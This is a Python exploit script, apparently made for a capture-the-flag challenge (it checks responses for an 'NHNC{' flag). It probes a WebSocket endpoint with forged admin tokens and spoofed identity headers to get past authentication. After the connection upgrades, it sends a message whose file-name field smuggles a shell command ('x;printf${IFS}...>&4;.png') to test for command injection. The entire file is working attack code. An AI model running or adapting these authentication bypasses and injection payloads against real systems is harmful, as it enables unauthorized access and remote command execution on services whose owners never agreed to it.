#!/usr/bin/env python3
import argparse
import base64
import json
import os
import socket
import struct
import time
import urllib.parse
from pathlib import Path


def frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    if len(data) < 126:
        hdr = b"\x81" + bytes([0x80 | len(data)])
    else:
        hdr = b"\x81" + bytes([0x80 | 126]) + struct.pack("!H", len(data))
    return hdr + key + bytes(b ^ key[i % 4] for i, b in enumerate(data))


def recv(sock, timeout=4):
    sock.settimeout(timeout)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        n = b2 & 0x7F
        if n == 126:
            n = struct.unpack("!H", sock.recv(2))[0]
        elif n == 127:
            n = struct.unpack("!Q", sock.recv(8))[0]
        mask = sock.recv(4) if (b2 & 0x80) else b""
        data = b""
        while len(data) < n:
            chunk = sock.recv(n - len(data))
            if not chunk:
                break
            data += chunk
        if mask:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"opcode": b1, "payload": data.decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def connect(base, path="/ws", headers=None):
    u = urllib.parse.urlparse(base)
    port = u.port or 80
    sock = socket.create_connection((u.hostname, port), timeout=5)
    key = base64.b64encode(os.urandom(16)).decode()
    lines = [
        f"GET {path} HTTP/1.1",
        f"Host: {u.hostname}:{port}",
        "Upgrade: websocket",
        "Connection: Upgrade",
        f"Sec-WebSocket-Key: {key}",
        "Sec-WebSocket-Version: 13",
        "User-Agent: codex-ws-handshake-auth/1.0",
    ]
    for k, v in (headers or {}).items():
        lines.append(f"{k}: {v}")
    req = "\r\n".join(lines) + "\r\n\r\n"
    sock.sendall(req.encode())
    hs = b""
    sock.settimeout(5)
    while b"\r\n\r\n" not in hs and len(hs) < 8192:
        hs += sock.recv(1024)
    return sock, hs.decode("iso-8859-1", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_ws_handshake_auth_probe.json")
    args = ap.parse_args()

    nonce = "WHA" + os.urandom(4).hex()
    fake_token = "v1|username=whale|role=admin|exp=9999999999.00.00"
    b64msg = base64.urlsafe_b64encode(b"v1|username=whale|role=admin|exp=9999999999").decode().rstrip("=")
    fake_wire_token = b64msg + "." + ("00" * 40)
    process = json.dumps({"type": "process", "name": f"x;printf${{IFS}}{nonce}>&4;.png"}, separators=(",", ":"))
    cases = [
        ("query_token", f"/ws?token={urllib.parse.quote(fake_wire_token)}", {}),
        ("query_user_role", "/ws?username=whale&role=admin", {}),
        ("query_auth_fields", f"/ws?type=auth&username=whale&role=admin&token={urllib.parse.quote(fake_wire_token)}", {}),
        ("cookie_token", "/ws", {"Cookie": f"token={fake_wire_token}; username=whale; role=admin"}),
        ("cookie_sid_admin", "/ws", {"Cookie": "sid=whale; username=whale; role=admin"}),
        ("subprotocol_token", "/ws", {"Sec-WebSocket-Protocol": fake_wire_token}),
        ("subprotocol_auth_json", "/ws", {"Sec-WebSocket-Protocol": base64.urlsafe_b64encode(b'{"username":"whale","role":"admin"}').decode().rstrip("=")}),
        ("authorization_bearer", "/ws", {"Authorization": f"Bearer {fake_wire_token}"}),
        ("x_forwarded_user", "/ws", {"X-Forwarded-User": "whale", "X-Role": "admin"}),
    ]
    transcript = []
    for name, path, headers in cases:
        rec = {"case": name, "path": path, "headers": headers, "frames": []}
        try:
            sock, hs = connect(args.base, path, headers)
            rec["handshake"] = hs
            rec["upgraded"] = " 101 " in hs.splitlines()[0]
            if rec["upgraded"]:
                sock.sendall(frame(process))
                rec["frames"].append({"direction": "send", "payload": process})
                time.sleep(0.1)
                for _ in range(4):
                    fr = recv(sock, timeout=3)
                    rec["frames"].append({"direction": "recv", "frame": fr})
                    if fr and (nonce in fr.get("payload", "") or "NHNC{" in fr.get("payload", "")):
                        break
                    if fr and fr.get("error") == "TimeoutError":
                        break
            sock.close()
        except Exception as e:
            rec["error"] = type(e).__name__
            rec["message"] = str(e)
        transcript.append(rec)
        flat = " | ".join(str(x.get("frame", "")) for x in rec["frames"] if x.get("direction") == "recv")
        print(name, "upgraded", rec.get("upgraded"), "=>", flat[:500])

    Path(args.out).write_text(json.dumps({"base": args.base, "nonce": nonce, "transcript": transcript}, indent=2, sort_keys=True), encoding="utf-8")
    print("nonce", nonce)


if __name__ == "__main__":
    main()
